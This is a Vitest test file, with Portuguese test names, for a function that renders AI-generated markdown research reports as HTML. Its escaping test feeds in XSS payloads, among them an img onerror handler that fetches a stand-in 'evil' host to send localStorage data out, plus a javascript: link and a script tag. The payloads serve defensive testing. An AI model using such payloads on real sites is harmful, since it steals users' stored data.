import { describe, it, expect } from 'vitest';
import { renderMarkdownReport } from '../src/utils/markdown.js';

const render = (html) => {
  const host = document.createElement('div');
  host.innerHTML = html;
  return host;
};

describe('renderMarkdownReport', () => {
  const report = `## Resumo executivo
- primeira descoberta
- segunda descoberta
**destaque** e *ênfase*

## Oportunidades de design
Texto corrido da seção.

## Hipóteses para validar com usuários reais
1. **H1** confiança: alta
2. **H2** confiança: média
3. **H3** confiança: baixa`;

  it('monta as seções com os estilos existentes', () => {
    const host = render(renderMarkdownReport(report, { personaName: 'Ana' }));
    const sections = host.querySelectorAll('.report-section');

    expect(sections.length).toBe(3);
    expect(host.querySelectorAll('.insight-card').length).toBe(2);
    expect(host.textContent).toContain('Entrevista com: Ana');
    expect(host.innerHTML).toContain('banner-warning');
  });

  it('usa as cores e classes de confiança esperadas', () => {
    const html = renderMarkdownReport(report, { personaName: 'Ana' });
    expect(html).toContain('var(--violet-400)');
    expect(html).toContain('hyp-confidence alta');
    expect(html).toContain('hyp-confidence media');
    expect(html).toContain('hyp-confidence baixa');
  });

  it('escapa conteúdo malicioso vindo da IA', () => {
    const evil = `## Resumo executivo
- <img src=x onerror="fetch('https://evil/'+localStorage.personacraft_data)">
- [clique](javascript:alert(1))
<script>alert('xss')</script>`;

    const host = render(renderMarkdownReport(evil, { personaName: '<img src=x onerror=alert(1)>' }));

    expect(host.querySelectorAll('script')).toHaveLength(0);
    expect(host.querySelectorAll('img')).toHaveLength(0);
    expect(host.querySelectorAll('a[href^="javascript"]')).toHaveLength(0);
    const handlers = [...host.querySelectorAll('*')].filter((el) =>
      [...el.attributes].some((attr) => attr.name.toLowerCase().startsWith('on'))
    );
    expect(handlers).toHaveLength(0);
    // o payload continua legível como texto
    expect(host.textContent).toContain('<img src=x');
  });

  it('escapa o contexto do estudo de tendência', () => {
    const html = renderMarkdownReport('## Resumo especulativo\n- ok', {
      type: 'trend',
      config: { domain: '<b>saúde</b>', year: 2028, hypothesis: 'IA na atenção básica' },
    });
    expect(html).toContain('&lt;b&gt;saúde');
    expect(html).toContain('2028');
    expect(html).toContain('banner-teal');
  });

  it('resiste a relatório vazio ou nulo', () => {
    expect(() => renderMarkdownReport(undefined)).not.toThrow();
    expect(renderMarkdownReport('', {})).toContain('Relatório de Insights Sintéticos');
  });
});
